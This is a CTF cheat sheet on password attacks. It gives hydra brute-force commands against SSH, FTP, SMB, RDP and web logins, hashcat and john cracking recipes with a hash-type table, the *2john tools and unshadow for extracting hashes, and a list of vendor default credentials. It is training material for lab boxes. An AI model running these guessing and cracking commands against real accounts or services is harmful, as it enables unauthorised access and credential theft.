# Passwords — online guessing, cracking, default credentials

> **What is going on.** A hash cannot be reversed; cracking is hashing guesses until one matches, so the quality of the guess list matters more than speed. Online guessing against a live service is far slower and can lock accounts. On CTF boxes the usual win is not cracking at all but reusing a password found elsewhere. Background: [00-concepts.md §7](00-concepts.md#7-passwords-and-hashes).

Kerberos / NTLM hash types and domain spraying: [AD/02-kerberos-and-credentials.md](../../AD/01-cheatsheets/02-kerberos-and-credentials.md).
Web-side hashes, JWT, Flask cookies: [Web/web-crypto.md](../../Web/01-cheatsheets/ctf-cheatsheets/web/web-crypto.md).

## 1. Wordlists on this machine

```bash
tar -xzf ~/SecLists/Passwords/Leaked-Databases/rockyou.txt.tar.gz -C ~/SecLists/Passwords/Leaked-Databases/     # do this BEFORE the CTF
R=~/SecLists/Passwords/Leaked-Databases/rockyou.txt
ls ~/SecLists/Passwords/Common-Credentials/ ~/SecLists/Passwords/Default-Credentials/ ~/SecLists/Usernames/
ls /usr/share/doc/hashcat/rules/           # best66.rule, dive.rule, rockyou-30000.rule, d3ad0ne.rule (hashcat 7: best64 was renamed best66)
```

Build a target-specific list (often the intended solution):

```bash
cewl -d 2 -m 5 -w cewl.txt http://box.htb/                      # words from the site (cewl not installed here)
curl -s http://box.htb/ | grep -oE '[A-Za-z]{5,}' | sort -u > words.txt        # poor man's cewl
hashcat --stdout words.txt -r /usr/share/doc/hashcat/rules/best66.rule | sort -u > custom.txt
printf '%s\n' {Spring,Summer,Autumn,Fall,Winter}{2024,2025,2026}{,\!} Password1 'P@ssw0rd' Welcome1 'Welcome123!' > seasons.txt
```

## 2. Online guessing (hydra)

```bash
hydra -L users.txt -P pass.txt ssh://$T -t 4 -f
hydra -l admin -P $R ftp://$T
hydra -L users.txt -P pass.txt smb://$T;   hydra -l administrator -P pass.txt rdp://$T -t 1
hydra -l admin -P $R $T http-post-form '/login.php:username=^USER^&password=^PASS^:F=Invalid' -V       # F= failure text, S= success text
hydra -l admin -P $R $T http-get /protected/                                                           # HTTP basic
hydra -C ~/SecLists/Passwords/Default-Credentials/ftp-betterdefaultpasslist.txt ftp://$T               # user:pass pairs
hydra -L users.txt -e nsr ssh://$T          # n = empty, s = same as login, r = reversed login
```

Web logins with CSRF tokens or JSON bodies: use `ffuf` (`-X POST -d '{"u":"admin","p":"FUZZ"}' -H 'Content-Type: application/json' -fc 401`)
or [Web/scripts/http_session.py](../../Web/scripts/http_session.py). Check lockout first; CTF boxes rarely need more than a small list.

## 3. Identify, then crack

| Looks like | Type | hashcat `-m` |
|---|---|---|
| 32 hex | MD5 / NTLM (context decides) | 0 / 1000 |
| 40 hex | SHA-1 | 100 |
| 64 hex | SHA-256 | 1400 |
| 128 hex | SHA-512 | 1700 |
| `hash:salt` (32 hex + salt) | `md5($salt.$pass)` and friends | 20 (10 for `md5($pass.$salt)`) |
| `$1$` | md5crypt | 500 |
| `$5$` / `$6$` | sha256crypt / sha512crypt (`/etc/shadow`) | 7400 / 1800 |
| `$2a$` `$2b$` `$2y$` | bcrypt | 3200 |
| `$y$` | yescrypt (new `/etc/shadow`) | not in hashcat → `john --format=crypt` |
| `$P$` / `$H$` | phpass (WordPress, phpBB) | 400 |
| `$S$` | Drupal 7 | 7900 |
| `pbkdf2_sha256$…` | Django | 10000 |
| `sha256:iter:salt:hash` (base64) | PBKDF2-HMAC-SHA256 (Gitea, Werkzeug after conversion) | 10900 |
| `*` + 40 hex | MySQL 4.1+ | 300 |
| `eyJ…` three parts | JWT HS256 | 16500 |
| `$keepass$` | KeePass | 13400 |
| `$zip2$` / `$pkzip$` | ZIP | 13600 / 17200, 17225 |
| `$7z$` · `$rar5$` | 7-Zip · RAR5 | 11600 · 13000 |
| `$office$` · `$pdf$` | MS Office · PDF | 9400–9600 · 10500 |
| `$sshng$` | SSH private key passphrase | 22911 / 22921 / 22931 |
| `$DCC2$` | cached domain creds | 2100 |
| `$krb5tgs$` · `$krb5asrep$` | Kerberoast · AS-REP | 13100 · 18200 |
| `user::dom:…` | NetNTLMv2 | 5600 |

All mode numbers above were checked against the installed hashcat 7.1.2 (`hashcat -hh` prints the full table).

```bash
hashcat -m 1800 h.txt $R                                   # dictionary
hashcat -m 0 h.txt $R -r /usr/share/doc/hashcat/rules/best66.rule
hashcat -m 0 h.txt -a 3 '?d?d?d?d?d?d'                     # mask: 6 digits     ?l lower ?u upper ?d digit ?s symbol ?a all
hashcat -m 0 h.txt -a 6 words.txt '?d?d?d'                 # word + 3 digits     (-a 7 = mask + word)
hashcat -m 0 h.txt --show;  hashcat -m 0 h.txt --username --show
hashcat --identify h.txt                                   # guess the mode
hashcat -m 3200 h.txt small.txt                            # bcrypt is slow: short list, right user first
```

No GPU / in a VM: add `-D 1` or `--force` only if it refuses to start; expect slow speeds on bcrypt/sha512crypt/KeePass.

**File → hash** (`john` and its `*2john` tools are not installed here; one of these is needed for protected files):

```bash
zip2john a.zip > h;  rar2john a.rar > h;  7z2john.pl a.7z > h;  keepass2john d.kdbx > h;  ssh2john.py id_rsa > h
office2john.py f.docx > h;  pdf2john.pl f.pdf > h;  pfx2john.py c.pfx > h;  gpg2john k.asc > h;  bitlocker2john -i img > h
john h --wordlist=$R;  john h --show                       # strip the leading "filename:" before feeding hashcat
unshadow passwd shadow > h                                 # /etc/passwd + /etc/shadow
```

ZIP with a known file inside (legacy ZipCrypto) → known-plaintext attack with `bkcrack`, no password needed.
Online lookup for unsalted hashes: `crackstation.net`, `hashes.com` (if the CTF rules allow it).

## 4. Default and weak credentials

| Product | Try |
|---|---|
| Tomcat manager | `tomcat:tomcat` · `tomcat:s3cret` · `admin:admin` · `admin:tomcat` · `manager:manager` |
| Jenkins | `admin:admin` · `admin:password` · no auth on `/script` |
| MySQL / MariaDB | `root:` (empty) · `root:root` · `root:toor` |
| PostgreSQL | `postgres:postgres` |
| MSSQL | `sa:` · `sa:sa` · `sa:Password123` |
| MongoDB / Redis / Elasticsearch / Memcached | no auth |
| phpMyAdmin | `root:` · `root:root` · `pma:` |
| Grafana | `admin:admin` |
| Nagios | `nagiosadmin:nagios` · `nagiosadmin:PASSW0RD` |
| Zabbix | `Admin:zabbix` |
| RabbitMQ | `guest:guest` |
| Splunk | `admin:changeme` |
| Webmin / pfSense / routers | `admin:admin` · `admin:pfsense` · `root:root` |
| WordPress / Joomla / Drupal | `admin:admin` · `admin:password` · the site name |
| SNMP | community `public` · `private` |
| IPMI / iDRAC / iLO | `ADMIN:ADMIN` · `root:calvin` · `Administrator:<label on the box>` |
| FTP | `anonymous:anonymous` · `ftp:ftp` |
| Cisco / network | `cisco:cisco` · `admin:cisco` |
| Oracle | `scott:tiger` · `system:manager` · `dbsnmp:dbsnmp` |
| Linux boxes in labs | `root:toor` · `vagrant:vagrant` · `pi:raspberry` · `ubuntu:ubuntu` · `user:user` |

Then: username = password, hostname as password, product name + year, every credential already found on **every** service.
Lists: `~/SecLists/Passwords/Default-Credentials/`.
